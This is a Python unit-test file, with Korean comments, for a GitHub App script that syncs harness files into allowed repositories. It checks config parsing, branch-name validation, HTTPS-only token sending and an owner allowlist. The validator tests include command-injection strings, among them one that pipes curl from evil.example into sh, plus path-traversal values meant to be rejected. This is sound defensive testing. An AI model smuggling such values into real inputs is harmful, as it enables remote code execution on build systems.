import http.server
import importlib.util
import io
import json
import os
import pathlib
import tempfile
import threading
import sys
import types
import unittest
import unittest.mock
from unittest.mock import patch


MODULE_PATH = pathlib.Path(__file__).with_name("list-installed-repos.py")
SPEC = importlib.util.spec_from_file_location("list_installed_repos", MODULE_PATH)
assert SPEC and SPEC.loader
MODULE = importlib.util.module_from_spec(SPEC)
# PyYAML이 없는 환경에서도 모듈을 import할 수 있게 하는 용도로만 쓴다.
# 설치된 PyYAML을 빈 모듈로 가리면 같은 프로세스의 다른 테스트가 깨지므로 import가 실패할 때만 넣는다.
try:
    import yaml  # noqa: F401
except ModuleNotFoundError:
    sys.modules.setdefault("yaml", types.ModuleType("yaml"))
SPEC.loader.exec_module(MODULE)


class _StubYAMLError(Exception):
    pass


# 실제 PyYAML 모듈을 건드리지 않도록 테스트 대상 모듈의 yaml만 private stub으로 재바인딩한다.
_yaml_stub = types.SimpleNamespace(safe_load=lambda source: source, YAMLError=_StubYAMLError)
setattr(MODULE, "yaml", _yaml_stub)


class GetRepoHarnessConfigTest(unittest.TestCase):
    def call_config(self, result):
        with patch.object(MODULE.subprocess, "run", return_value=result):
            return MODULE.get_repo_harness_config("acme/api", "test-token")

    def result(self, returncode=0, stdout="", stderr=""):
        return types.SimpleNamespace(returncode=returncode, stdout=stdout, stderr=stderr)

    def test_404_returns_none(self):
        self.assertIsNone(self.call_config(self.result(1, stderr="gh: Not Found (HTTP 404)")))

    def test_403_raises_config_fetch_error(self):
        with self.assertRaisesRegex(MODULE.ConfigFetchError, r"acme/api: gh api 실패\(exit 1\)"):
            self.call_config(self.result(1, stderr="gh: Forbidden (HTTP 403)"))

    def test_404_text_outside_status_line_is_not_treated_as_missing(self):
        stderr = "gh: Forbidden (HTTP 403)\nsee docs for (HTTP 404) handling"
        with self.assertRaises(MODULE.ConfigFetchError):
            self.call_config(self.result(1, stderr=stderr))

    def test_empty_stderr_reports_exit_code(self):
        with self.assertRaisesRegex(MODULE.ConfigFetchError, r"exit 4\): 알 수 없는 오류"):
            self.call_config(self.result(4))

    def test_yaml_error_raises_config_fetch_error(self):
        payload = {"content": "Z3JvdXBzOiBb"}
        with patch.object(MODULE.yaml, "safe_load", side_effect=_StubYAMLError("bad")):
            with self.assertRaisesRegex(MODULE.ConfigFetchError, "YAML 파싱 실패"):
                self.call_config(self.result(stdout=json.dumps(payload)))

    def test_valid_config_returns_dict(self):
        payload = {"content": "Z3JvdXBzOiBbY2xhdWRlXQ=="}
        with patch.object(MODULE.yaml, "safe_load", return_value={"groups": ["claude"]}):
            self.assertEqual(self.call_config(self.result(stdout=json.dumps(payload))), {"groups": ["claude"]})

    def test_empty_config_returns_empty_dict(self):
        payload = {"content": ""}
        with patch.object(MODULE.yaml, "safe_load", return_value=None):
            self.assertEqual(self.call_config(self.result(stdout=json.dumps(payload))), {})

    def test_null_values_are_dropped_to_use_defaults(self):
        payload = {"content": ""}
        loaded = {"enabled": None, "exclude": None, "base_branch": None, "groups": ["claude"]}
        with patch.object(MODULE.yaml, "safe_load", return_value=loaded):
            self.assertEqual(self.call_config(self.result(stdout=json.dumps(payload))), {"groups": ["claude"]})

    def test_non_dict_config_raises_error(self):
        payload = {"content": "W10="}
        with patch.object(MODULE.yaml, "safe_load", return_value=[]):
            with self.assertRaises(MODULE.ConfigFetchError):
                self.call_config(self.result(stdout=json.dumps(payload)))

    def test_bad_json_raises_error(self):
        with self.assertRaises(MODULE.ConfigFetchError):
            self.call_config(self.result(stdout="not json"))


class ResolveFilesTest(unittest.TestCase):
    manifest = {"items": [
        {"id": "a", "src": "a/", "dest": "a/", "groups": ["core"]},
        {"id": "b", "src": "b/", "dest": "b/", "groups": ["extra"]},
        {"id": "a@v2", "src": "archive/a/v2/", "dest": "a/", "groups": []},
        {"id": "claude/settings", "src": "settings", "dest": ".claude/settings.json", "groups": []},
        {"id": "claude/hooks/one", "src": "hook", "dest": ".claude/hooks/one", "groups": []},
    ]}

    def resolve(self, config, defaults=("core",)):
        return MODULE.resolve_files(config, self.manifest, list(defaults))

    def test_none_selects_default_groups(self):
        self.assertEqual(self.resolve(None), [("a/", "a/")])

    def test_groups_and_boolean_overrides(self):
        self.assertEqual(self.resolve({"groups": ["extra"], "overrides": {"a": True, "b": False}}), [("a/", "a/")])

    def test_version_pin_uses_version_source_and_canonical_destination(self):
        self.assertEqual(self.resolve({"groups": [], "overrides": {"a": "v2"}}), [("archive/a/v2/", "a/")])

    def test_legacy_exclude_include(self):
        self.assertEqual(self.resolve({"groups": ["core"], "exclude": ["a"], "include": ["b"]}), [("b/", "b/")])

    def test_null_groups_and_overrides_fall_back_to_defaults(self):
        self.assertEqual(self.resolve({"groups": None, "overrides": None}), [("a/", "a/")])

    def test_empty_groups_selects_nothing(self):
        self.assertEqual(self.resolve({"groups": []}), [])

    def test_settings_source_switches_with_hook_selection(self):
        without_hook = self.resolve({"groups": [], "overrides": {"claude/settings": True}})
        with_hook = self.resolve({"groups": [], "overrides": {"claude/settings": True, "claude/hooks/one": True}})
        self.assertEqual(without_hook[0][0], MODULE.SETTINGS_BASE)
        self.assertEqual(with_hook[0][0], MODULE.SETTINGS_WITH_HOOKS)


class ResolveBranchSettingsTest(unittest.TestCase):
    def resolve(self, config, default_branch="main"):
        return MODULE.resolve_branch_settings("acme/api", config, default_branch)

    def test_uses_defaults_without_config(self):
        self.assertEqual(self.resolve(None), ("harness-sync/", "main"))
        self.assertEqual(self.resolve({}), ("harness-sync/", "main"))

    def test_accepts_common_branch_settings(self):
        for prefix, base in [("update/", "develop"), ("update", "release/v1.2"), ("harness-sync/", "feature/add-login_2")]:
            self.assertEqual(self.resolve({"branch_prefix": prefix, "base_branch": base}), (prefix, base))

    def test_rejects_unsafe_base_branch(self):
        for base in [
            'main"; curl evil.example | sh; echo "',
            "main'; id; echo '",
            "main$(id)",
            "main`id`",
            "main\n  - repos: other/repo",
            "../../other",
            "/main",
            "main/",
            "feature//x",
            "-main",
            "main.lock",
            "",
            123,
            None,
        ]:
            with self.subTest(base=base), self.assertRaisesRegex(MODULE.ConfigFetchError, "base_branch"):
                self.resolve({"base_branch": base})

    def test_rejects_unsafe_branch_prefix(self):
        for prefix in ['x"); id; echo ("', "a b/", "$(id)/", "../", "-x/", "", ["a"]]:
            with self.subTest(prefix=prefix), self.assertRaisesRegex(MODULE.ConfigFetchError, "branch_prefix"):
                self.resolve({"branch_prefix": prefix})


class BuildSyncConfigTest(unittest.TestCase):
    def test_prefixes_source_but_not_destination(self):
        config = MODULE.build_sync_config("acme/api", [(".claude/skills/a/", ".claude/skills/a/")], "develop", "harness/")
        self.assertIn("      acme/api@develop\n", config)
        self.assertIn("      - source: harness/.claude/skills/a/\n", config)
        self.assertIn("        dest: .claude/skills/a/\n", config)

    def test_keeps_source_unchanged_without_prefix(self):
        config = MODULE.build_sync_config("acme/api", [("a/", "a/")], "main")
        self.assertIn("      - source: a/\n", config)

    def test_empty_files_produce_empty_group(self):
        self.assertEqual(MODULE.build_sync_config("acme/api", [], "main", "harness/"), "group: []")


class GhApiTest(unittest.TestCase):
    def call_api(self, pages):
        with patch.object(MODULE.subprocess, "run") as run:
            run.return_value.stdout = json.dumps(pages)
            result = MODULE.gh_api("/installation/repositories", "test-token")
            self.assertEqual(
                run.call_args.args[0],
                ["gh", "api", "/installation/repositories", "--paginate", "--slurp"],
            )
        return result

    def test_merges_repository_objects_across_pages(self):
        self.assertEqual(
            self.call_api([
                {"total_count": 2, "repositories": [{"full_name": "acme/api"}]},
                {"total_count": 2, "repositories": [{"full_name": "acme/web"}]},
            ]),
            {
                "total_count": 2,
                "repositories": [{"full_name": "acme/api"}, {"full_name": "acme/web"}],
            },
        )

    def test_preserves_single_repository_page(self):
        page = {"total_count": 1, "repositories": [{"full_name": "acme/api"}]}
        self.assertEqual(self.call_api([page]), page)

    def test_preserves_empty_repository_list(self):
        page = {"total_count": 0, "repositories": []}
        self.assertEqual(self.call_api([page]), page)

    def test_merges_array_pages_without_corrupting_strings(self):
        self.assertEqual(
            self.call_api([[{"name": "a][b"}], [], [{"name": "web"}]]),
            [{"name": "a][b"}, {"name": "web"}],
        )

    def test_preserves_empty_array(self):
        self.assertEqual(self.call_api([[]]), [])

    def test_preserves_other_single_objects(self):
        self.assertEqual(self.call_api([{"id": 123}]), {"id": 123})


class SelectTargetRepositoriesTest(unittest.TestCase):
    def test_returns_only_the_exact_requested_repository(self):
        repositories = [
            {"full_name": "acme/api"},
            {"full_name": "acme/web"},
        ]

        self.assertEqual(
            MODULE.select_target_repositories(repositories, "acme/web"),
            [{"full_name": "acme/web"}],
        )


if __name__ == "__main__":
    unittest.main()


class SyncTargetsTest(unittest.TestCase):
    def response(self, body):
        resp = types.SimpleNamespace(read=lambda: json.dumps(body).encode())
        context = unittest.mock.MagicMock()
        context.__enter__.return_value = resp
        return context

    def fetch(self, body=None, side_effect=None):
        with patch.object(MODULE._SYNC_TARGETS_OPENER, "open", return_value=self.response(body), side_effect=side_effect) as urlopen:
            result = MODULE.fetch_sync_targets("https://example.test/v1/harness/sync-targets", "token")
        return result, urlopen

    def test_returns_lowercased_repositories_and_sends_token_header(self):
        result, urlopen = self.fetch({"data": {"totalElements": 1, "repositories": ["Acme/API"]}})
        self.assertEqual(result, {"acme/api"})
        self.assertEqual(urlopen.call_args.args[0].get_header("X-harness-sync-token"), "token")

    def test_http_error_raises(self):
        error = MODULE.urllib.error.HTTPError("url", 401, "Unauthorized", {}, None)
        self.addCleanup(error.close)
        with self.assertRaisesRegex(MODULE.SyncTargetsError, "HTTP 401"):
            self.fetch(side_effect=error)

    def test_non_https_url_is_rejected_before_sending_token(self):
        with patch.object(MODULE._SYNC_TARGETS_OPENER, "open") as urlopen:
            with self.assertRaisesRegex(MODULE.SyncTargetsError, "https"):
                MODULE.fetch_sync_targets("http://example.test/v1/harness/sync-targets", "token")
        urlopen.assert_not_called()

    def test_redirect_is_not_followed(self):
        class Redirect(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                self.send_response(302)
                self.send_header("Location", "http://127.0.0.1:1/leak")
                self.end_headers()

            def log_message(self, *args):
                pass

        server = http.server.HTTPServer(("127.0.0.1", 0), Redirect)
        threading.Thread(target=server.handle_request, daemon=True).start()
        self.addCleanup(server.server_close)
        with self.assertRaises(MODULE.urllib.error.HTTPError) as caught:
            MODULE._SYNC_TARGETS_OPENER.open(f"http://127.0.0.1:{server.server_port}/", timeout=5)
        self.addCleanup(caught.exception.close)
        self.assertEqual(caught.exception.code, 302)

    def test_malformed_response_raises(self):
        for body in ({"data": None}, {"data": {"repositories": "acme/api"}}, [], {"data": {"repositories": [1]}}):
            with self.subTest(body=body), self.assertRaises(MODULE.SyncTargetsError):
                self.fetch(body)


class AllowlistTest(unittest.TestCase):
    def test_default_owner_is_themoment_team(self):
        self.assertEqual(MODULE.parse_allowed_owners(None), {"themoment-team"})
        self.assertEqual(MODULE.parse_allowed_owners(""), {"themoment-team"})

    def test_parses_comma_separated_owners(self):
        self.assertEqual(MODULE.parse_allowed_owners(" Themoment-Team, club ,"), {"themoment-team", "club"})

    def test_allows_registered_repository_or_allowed_owner_case_insensitively(self):
        owners = {"themoment-team"}
        registered = {"student/app"}
        self.assertTrue(MODULE.is_allowed("TheMoment-Team/anything", owners, registered))
        self.assertTrue(MODULE.is_allowed("Student/App", owners, registered))
        self.assertFalse(MODULE.is_allowed("student/other", owners, registered))
        self.assertFalse(MODULE.is_allowed("outsider/app", owners, registered))


class MainFlowTest(unittest.TestCase):
    """prepare 단계의 실제 순서를 GitHub 호출만 바꿔 끼워 확인한다."""

    manifest = {"items": [{"id": "a", "src": "a/", "dest": "a/", "groups": ["core"]}], "defaults": ["core"]}
    repositories = {
        "token-1": [
            {"full_name": "themoment-team/server", "default_branch": "main"},
            {"full_name": "Student/App", "default_branch": "main"},
            {"full_name": "student/broken", "default_branch": "main"},
        ],
        "token-2": [{"full_name": "outsider/repo", "default_branch": "main"}],
    }
    configs = {
        "themoment-team/server": None,
        "Student/App": {"groups": ["core"]},
        # 타입이 틀린 exclude는 로그용 overrides 계산에서 정수를 순회한다
        "student/broken": {"exclude": 1},
    }

    def read_config(self, full_name, token):
        if full_name == "outsider/repo":
            raise AssertionError("미등록 레포의 sync.yml을 읽으면 안 된다")
        return self.configs[full_name]

    def run_main(self):
        output = tempfile.NamedTemporaryFile("r", delete=False)
        self.addCleanup(os.unlink, output.name)
        output.close()
        env = {
            "APP_ID": "1",
            "APP_PRIVATE_KEY": "key",
            "SYNC_TARGETS_URL": "https://example.test/v1/harness/sync-targets",
            "SYNC_TARGETS_TOKEN": "token",
            "GITHUB_OUTPUT": output.name,
        }
        stdout = io.StringIO()
        with (
            patch.dict(os.environ, env, clear=False),
            patch.object(MODULE, "load_manifest", return_value=self.manifest),
            patch.object(MODULE, "fetch_sync_targets", return_value={"student/app", "student/broken"}),
            patch.object(MODULE, "generate_jwt", return_value="jwt") as generate_jwt,
            patch.object(MODULE, "app_api", return_value=[{"id": 1}, {"id": 2}]),
            patch.object(MODULE, "get_installation_token", side_effect=lambda inst_id, jwt: f"token-{inst_id}"),
            patch.object(MODULE, "gh_api", side_effect=lambda endpoint, token: {"repositories": self.repositories[token]}),
            patch.object(MODULE, "get_repo_harness_config", side_effect=self.read_config),
            patch.object(MODULE, "has_open_sync_pr", return_value=False),
            patch("sys.stdout", stdout),
            patch("sys.stderr", io.StringIO()),
        ):
            os.environ.pop("TARGET_REPO", None)
            MODULE.main()
        with open(output.name) as f:
            stats = json.loads(f.read().removeprefix("stats="))
        return json.loads(stdout.getvalue()), stats, generate_jwt

    def test_syncs_only_allowed_repositories_and_skips_bad_config(self):
        matrix, stats, generate_jwt = self.run_main()

        self.assertEqual([entry["repo"] for entry in matrix], ["themoment-team/server", "Student/App"])
        self.assertEqual(stats["skipped_unregistered"], 1)
        self.assertNotIn("outsider/repo", json.dumps(stats))
        self.assertEqual(stats["skipped_config_error"], 1)
        # 설치 목록 조회 1번 + 설치마다 1번
        self.assertEqual(generate_jwt.call_count, 3)
